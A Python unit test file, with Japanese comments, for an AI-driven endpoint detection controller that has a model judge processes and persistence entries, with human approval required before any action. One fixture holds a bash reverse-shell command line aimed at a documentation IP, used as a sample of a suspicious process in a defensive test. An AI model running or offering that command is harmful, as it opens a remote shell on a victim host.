"""Huginnを判定役にするバックエンドの単体テスト(モデルは呼ばない)。"""
from __future__ import annotations

import json
import os
import stat
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import httpx

REPO_ROOT = Path(__file__).parent.parent
sys.path.insert(0, str(REPO_ROOT / "agent_controller"))

from audit import AuditLog  # noqa: E402
from huginn_backend import HuginnJudge, HuginnReviewer, HuginnUnavailable, ReviewStore  # noqa: E402
from main import _is_sensor_error  # noqa: E402
from pending_queue import PendingQueue  # noqa: E402
from schemas import Snapshot  # noqa: E402

CONFIG = {"autonomy_level": "full_auto", "triage": {"enable_virustotal_lookup": False}}


def _process(pid, path="/home/u/tool", **fields):
    return {"pid": pid, "ppid": 1, "name": Path(path).name, "image_path": path,
            "signature_status": "Unsigned", "sha256": "aa", **fields}


def _entry(name, command="/usr/bin/true"):
    return {"source": "systemd:system", "name": name, "command": command}


class FakeSensor:
    def __init__(self, processes=(), persistence=()):
        self.processes = list(processes)
        self.persistence = list(persistence)
        self.count = 0

    def get_snapshot(self):
        self.count += 1
        return Snapshot(snapshot_id=f"snap-{self.count}", taken_at="t", processes=self.processes,
                        persistence=self.persistence)

    def execute(self, *args):
        raise AssertionError("Huginnの判定だけで実行してはならない")


class FakeJudge:
    def __init__(self, verdict="benign", error=None, during=None):
        self.verdict = verdict
        self.error = error
        self.during = during
        self.batches = []

    def judge(self, findings):
        self.batches.append(findings)
        if self.during:
            self.during()
        if self.error:
            raise HuginnUnavailable(self.error)
        return {"model": "m", "judgments": {
            f["id"]: {"id": f["id"], "verdict": self.verdict, "confidence": "low", "reason": "理由"} for f in findings
        }}


class ReviewerTest(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.queue = PendingQueue(str(self.dir / "pending.json"))
        self.time = 1000.0

    def _reviewer(self, judge, **kwargs):
        self.store = ReviewStore(str(self.dir / "reviews.json"), now=lambda: self.time)
        return HuginnReviewer(judge, self.store, AuditLog(str(self.dir / "audit.jsonl")), self.queue,
                              now=lambda: self.time, **kwargs)

    def _events(self):
        return [json.loads(line)["event"] for line in (self.dir / "audit.jsonl").read_text().splitlines()]

    def test_same_binary_is_judged_once_and_remembered_across_restarts(self):
        judge = FakeJudge()
        sensor = FakeSensor([_process(10), _process(11)])
        self._reviewer(judge).run_cycle(sensor, CONFIG)
        self._reviewer(judge).run_cycle(sensor, CONFIG)
        self.assertEqual([len(b) for b in judge.batches], [1])

    def test_changed_binary_is_judged_again(self):
        judge = FakeJudge()
        reviewer = self._reviewer(judge)
        reviewer.run_cycle(FakeSensor([_process(10)]), CONFIG)
        reviewer.run_cycle(FakeSensor([_process(10, sha256="bb")]), CONFIG)
        self.assertEqual(len(judge.batches), 2)

    def test_expired_review_is_judged_again(self):
        judge = FakeJudge()
        reviewer = self._reviewer(judge)
        reviewer.run_cycle(FakeSensor([_process(10)]), CONFIG)
        self.time += 31 * 86400
        reviewer.run_cycle(FakeSensor([_process(10)]), CONFIG)
        self.assertEqual(len(judge.batches), 2)

    def test_alert_waits_for_a_human_even_at_full_auto_and_is_not_repeated(self):
        reviewer = self._reviewer(FakeJudge("malicious"))
        sensor = FakeSensor([_process(10)])
        reviewer.run_cycle(sensor, CONFIG)
        reviewer.run_cycle(sensor, CONFIG)
        pending = self.queue.list()
        self.assertEqual([p["action"]["pid"] for p in pending], [10])
        self.assertEqual(pending[0]["action"]["action"], "suspend_process")
        self.assertIn("未確認", pending[0]["reason"])

    def test_denied_item_is_not_proposed_for_a_new_process(self):
        reviewer = self._reviewer(FakeJudge("suspicious"))
        reviewer.run_cycle(FakeSensor([_process(10)]), CONFIG)
        entry = self.queue.pop(self.queue.list()[0]["id"])
        reviewer.store.dismiss(entry["review_key"])
        reviewer.run_cycle(FakeSensor([_process(20)]), CONFIG)
        self.assertEqual(self.queue.list(), [])

    def test_process_that_exited_during_judgment_is_not_proposed(self):
        sensor = FakeSensor([_process(10)])
        judge = FakeJudge("malicious", during=lambda: sensor.processes.clear())
        self._reviewer(judge).run_cycle(sensor, CONFIG)
        self.assertEqual(self.queue.list(), [])

    def test_observe_level_only_records(self):
        self._reviewer(FakeJudge("malicious")).run_cycle(
            FakeSensor([_process(10)]), {**CONFIG, "autonomy_level": "observe"}
        )
        self.assertEqual(self.queue.list(), [])
        self.assertIn("huginn_judgment", self._events())

    def test_persistence_baseline_then_only_new_entries(self):
        judge = FakeJudge("suspicious")
        reviewer = self._reviewer(judge)
        reviewer.run_cycle(FakeSensor(persistence=[_entry("a")]), CONFIG)
        self.assertEqual(judge.batches, [])
        reviewer.run_cycle(FakeSensor(persistence=[_entry("a"), _entry("evil", "/tmp/x")]), CONFIG)
        self.assertEqual([f["name"] for f in judge.batches[0]], ["evil"])
        self.assertEqual(self.queue.list()[0]["action"],
                         {"action": "remove_persistence", "source": "systemd:system", "name": "evil"})

    def test_items_with_concrete_signs_come_first_and_get_a_larger_quota(self):
        judge = FakeJudge()
        reviewer = self._reviewer(judge, batch_size=1, max_batches_per_hour=1)
        ordinary = [_process(i, f"/home/u/t{i}") for i in range(3)]
        reviewer.run_cycle(FakeSensor(ordinary), CONFIG)
        reviewer.run_cycle(FakeSensor(ordinary), CONFIG)
        self.assertEqual(len(judge.batches), 1)
        shell = _process(9, "/usr/bin/bash", command_line="bash -i >& /dev/tcp/198.51.100.7/1 0>&1",
                         signature_status="TrustedOther")
        reviewer.run_cycle(FakeSensor([*ordinary, shell]), CONFIG)
        self.assertEqual([f["name"] for f in judge.batches[1]], ["bash"])
        self.time += 3601
        reviewer.run_cycle(FakeSensor(ordinary), CONFIG)
        self.assertEqual(len(judge.batches), 3)

    def test_unavailable_model_is_recorded_and_retried(self):
        judge = FakeJudge(error="down")
        reviewer = self._reviewer(judge)
        reviewer.run_cycle(FakeSensor([_process(10)]), CONFIG)
        self.assertIn("llm_unavailable", self._events())
        judge.error = None
        reviewer.run_cycle(FakeSensor([_process(10)]), CONFIG)
        self.assertEqual(len(judge.batches), 2)


class JudgeProcessTest(unittest.TestCase):
    def _judge(self, script, timeout=10):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        python = Path(tmp.name) / ".venv/bin/python"
        python.parent.mkdir(parents=True)
        python.write_text(f"#!{sys.executable}\n{script}")
        python.chmod(python.stat().st_mode | stat.S_IXUSR)
        return HuginnJudge(tmp.name, timeout=timeout)

    def test_api_keys_are_not_passed_and_unknown_ids_are_dropped(self):
        script = (
            "import json,os,sys\nsent=json.load(sys.stdin)['findings']\n"
            "keys=[k for k in os.environ if 'API_KEY' in k or 'TOKEN' in k]\n"
            "print(json.dumps({'model':'m','judgments':["
            "{'id':sent[0]['id'],'verdict':'benign','confidence':'low','reason':','.join(keys)},"
            "{'id':'other','verdict':'malicious','confidence':'high','reason':''}]}))\n"
        )
        with mock.patch.dict(os.environ, {"OPENROUTER_API_KEY": "x", "VIRUSTOTAL_API_KEY": "y",
                                          "AI_EDR_SENSOR_TOKEN": "z"}, clear=False):
            result = self._judge(script).judge([{"id": "a"}])
        self.assertEqual(list(result["judgments"]), ["a"])
        for name in ("OPENROUTER_API_KEY", "VIRUSTOTAL_API_KEY", "AI_EDR_SENSOR_TOKEN"):
            self.assertNotIn(name, result["judgments"]["a"]["reason"])

    def test_failures_become_unavailable(self):
        for script, timeout in (("import sys;sys.exit(1)", 10), ("print('{}')", 10), ("import time;time.sleep(5)", 0.3)):
            with self.subTest(script=script), self.assertRaises(HuginnUnavailable):
                self._judge(script, timeout).judge([{"id": "a"}])


class ErrorSourceTest(unittest.TestCase):
    def test_model_errors_are_not_reported_as_sensor_errors(self):
        def error(url):
            return httpx.ConnectError("x", request=httpx.Request("POST", url))

        self.assertTrue(_is_sensor_error(error("http://127.0.0.1:8765/sensors/snapshot"), "http://127.0.0.1:8765"))
        self.assertFalse(_is_sensor_error(error("https://openrouter.ai/api/v1/x"), "http://127.0.0.1:8765"))


if __name__ == "__main__":
    unittest.main()
